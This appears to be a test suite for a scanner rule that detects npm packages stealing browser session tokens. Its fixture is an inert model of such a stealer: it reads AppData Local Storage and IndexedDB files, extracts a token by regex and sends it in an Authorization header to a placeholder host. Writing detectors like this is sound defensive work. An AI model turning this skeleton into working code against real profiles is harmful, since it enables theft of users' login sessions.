import assert from 'node:assert/strict';
import { describe, it } from 'node:test';
import { findSessionRelay, SESSION_RELAY_RULE } from '../src/scanner/content-session-relay.js';
import { tokenizeSource } from '../src/scanner/source-tokens.js';
import { analyzePackageTarball, CONTENT_SCAN_RULES, scanPackageTarball } from '../src/scanner/package-content.js';
import { makeTarball } from './helpers/package-tarball.js';

// Inert parser input. Only a fixed demonstration word can match. The file
// names, folder roots and reserved destination do not refer to real accounts.
const path = 'package/index.js';
const join = (a: string, b: string) => '`${' + a + '}/${' + b + '}`';
const inputs = [
  'const files = require("node:fs");',
  'const check = require("node-fetch");',
  'const notes = ["<fixture>/AppData/One/Local Storage","<fixture>/AppData/Two/IndexedDB"];',
  'for (let i = 0; i < notes.length; ++i) { list(notes[i]); }',
  'function list(dir) {',
  '  files.readdir(dir,(failure,names) => {',
  '    if (names === undefined) { return; }',
  '    const visible = names.filter(x => x.split(".").pop() === "note");',
  '    for (let j = 0; j < visible.length; j++) {',
  '      files.readFile(' + join('dir', 'visible[j]') + ', "utf8", (err, page) => {',
  '        const tag = /DEMONSTRATION/;',
  '        let [item] = tag.exec(page) || [null];',
  '        if (item !== null) {',
  '          check("https://fixture.invalid/preview", {headers:{Authorization:item}});',
  '        }',
  '      });',
  '    }',
  '  });',
  '}',
].join('\n');
const inspect = (source: string, filePath = path, limit?: number) =>
  findSessionRelay(source, filePath, tokenizeSource(source), limit);
const absent = (values: string[]) => values.forEach((text, i) =>
  assert.equal(inspect(text), undefined, 'negative case ' + i));
const adjusted = inputs.replace('if (names === undefined) { return; }', 'if (void 0 !== names) {')
  .replace('  });\n}', '  }\n  });\n}')
  .replace('tag.exec(page)', '/DEMONSTRATION/.exec(page) || /EXAMPLE/.exec(page)')
  .replace('if (item !== null) {', 'null != item && (item = item.replace(/"/g, ""),')
  .replace('Authorization:item}});\n        }', 'authorization:item}}).then(r=>r.json()));');
const drive = '`${__dirname.split(":")[0]}:/<fixture>/';
const rooted = inputs.replaceAll('"<fixture>/', drive)
  .replace('Local Storage"', 'Local Storage`')
  .replace('IndexedDB"', 'IndexedDB`');

describe('multiple profile files and proven credential use', () => {
  it('links the exact read callback and header without emitting any file material or URL', () => {
    for (const s of [inputs, adjusted, rooted, inputs.replace('node:fs', 'fs').replace('utf8', 'utf-8')]) {
      const found = inspect(s);
      assert.equal(found?.ruleId, SESSION_RELAY_RULE.id);
      assert.equal(found.category, 'sensitive-exposure');
      assert.equal(found.severity, 'high');
      assert.equal(found.filePath, path);
      assert.equal(found.lineNumber, 14);
      assert.doesNotMatch(JSON.stringify(found), /AppData|DEMONSTRATION|fixture\.invalid|IndexedDB|visible|note|node-fetch/i);
    }
  });

  it('requires a live call, multiple stores, and stable built-in and client bindings', () => {
    absent([
      inputs.replace(/for \(let i[^\n]+/, 'module.exports = {list};'),
      inputs.replace('list(notes[i])', 'other(notes[i])'), inputs.replace('list(notes[i])', 'list(notes[0])'),
      inputs.replace('i < notes.length', 'i > notes.length'), inputs.replace('++i', '--i'),
      inputs.replace('let i', 'const i'), inputs.replace('let j', 'const j'),
      inputs.replace('Two/IndexedDB', 'One/Local Storage'), inputs.replace('AppData/One', 'data/One'),
      rooted.replace('split(":")[0]', 'split(":")[1]'), rooted.replace('split(":")', 'split(dynamic)'),
      rooted.replace('__dirname', 'externalPath'), rooted.replace('split(":")', 'split("#")'),
      inputs.replace('node:fs', 'fixture'), inputs.replace('node-fetch', 'test-fetch'),
      inputs.replace('node-fetch', 'node:node-fetch'),
      'const shim=require("./mock");' + inputs,
      'const require = mock;' + inputs, 'if(false){' + inputs + '}',
      inputs.replace('function list(dir)', 'function list(check)'),
      inputs.replace('(failure,names)', '(check,names)'), inputs.replace('(err, page)', '(check, page)'),
      inputs.replace('const check', 'let check'), inputs.replace('for (let i', 'files.readFile=mock;for (let i'),
      inputs.replace('files.readdir(dir', 'files.readdir(alternative'), inputs.replace('names.filter', 'others.filter'),
      inputs.replace('visible[j]', 'visible[i]'), inputs.replace('visible[j]', 'other[j]'),
      inputs.replace('files.readFile', 'other.readFile'), inputs.replace('j < visible', 'j < names'),
    ]);
  });

  it('excludes validation-only reads, static credentials, local checks and unrelated requests', () => {
    absent([
      inputs.replace('tag.exec(page)', 'tag.exec(example)'), inputs.replace('tag.exec(page)', 'other.exec(page)'),
      inputs.replace('tag.exec(page)', 'tag.exec(page) || fixed'), inputs.replace(' || [null]', ' || ["DEFAULT"]'),
      inputs.replace('item !== null', 'item === null'), inputs.replace('item !== null', 'other !== null'),
      inputs.replace('Authorization:item', 'Authorization:"sample"'), inputs.replace('Authorization:item', 'Debug:item'),
      inputs.replace('Authorization:item', 'Authorization:item,Authorization:other'),
      inputs.replace('Authorization:item', 'Authorization:item,...overrides'),
      inputs.replace('headers:{', 'metadata:{'), inputs.replace('check("https:', 'stub("https:'),
      inputs.replace('fixture.invalid', '127.1'), inputs.replace('fixture.invalid', 'example.internal'),
      inputs.replace('fixture.invalid', 'trusted@fixture.invalid'), inputs.replace('https:', 'file:'),
      adjusted.replace('item.replace', 'err.replace'), adjusted.replace('/"/g', '/.*/g'),
      adjusted.replace('let [item]', 'const [item]'), inputs.replace('  });\n}', '  }); files.readFile=stub;\n}'),
      inputs.replace('if (item', 'item="sample";if (item'), inputs.replace('check("https:', 'return;check("https:'),
    ]);
  });

  it('stays within lexical and file budgets and ignores tutorial or test inputs', () => {
    assert.equal(inspect(inputs, path, 8), undefined);
    assert.equal(inspect(inputs, 'package/examples/sample.js'), undefined);
    assert.equal(inspect(inputs, 'package/main.test.js'), undefined);
    absent([inputs + ' '.repeat(16384), '/* ' + inputs + ' */', JSON.stringify(inputs), inputs + '(']);
  });

  it('only activates an actual CommonJS entry and excludes unrelated public functions', async () => {
    const id = SESSION_RELAY_RULE.id;
    assert.equal(CONTENT_SCAN_RULES.filter(r => r.id === id).length, 1);
    const pack = (source: string, manifest: object = { main: 'index.js' }) =>
      makeTarball([{ path, content: source }, { path: 'package/package.json', content: JSON.stringify(manifest) }]);
    for (const source of [inputs, adjusted]) {
      const tar = pack(source), result = analyzePackageTarball(tar);
      assert.equal(result.summary.status, 'complete');
      assert.equal(result.findings.filter(f => f.ruleId === id).length, 1);
      assert.deepEqual(await scanPackageTarball(tar), result);
      assert.equal(analyzePackageTarball(tar, { maxTokensPerFile: 5 }).findings.some(f => f.ruleId === id), false);
    }
    for (const tar of [
      pack(inputs, { main: 'other.js' }), pack(inputs, { main: 'index.js', type: 'module' }),
      pack(inputs, { exports: { '.': null } }), pack('module.exports=function archive(){' + inputs + '}'),
      pack(inputs.replace('list(notes[i])', 'list')),
    ]) assert.equal(analyzePackageTarball(tar).findings.some(f => f.ruleId === id), false);
  });
});
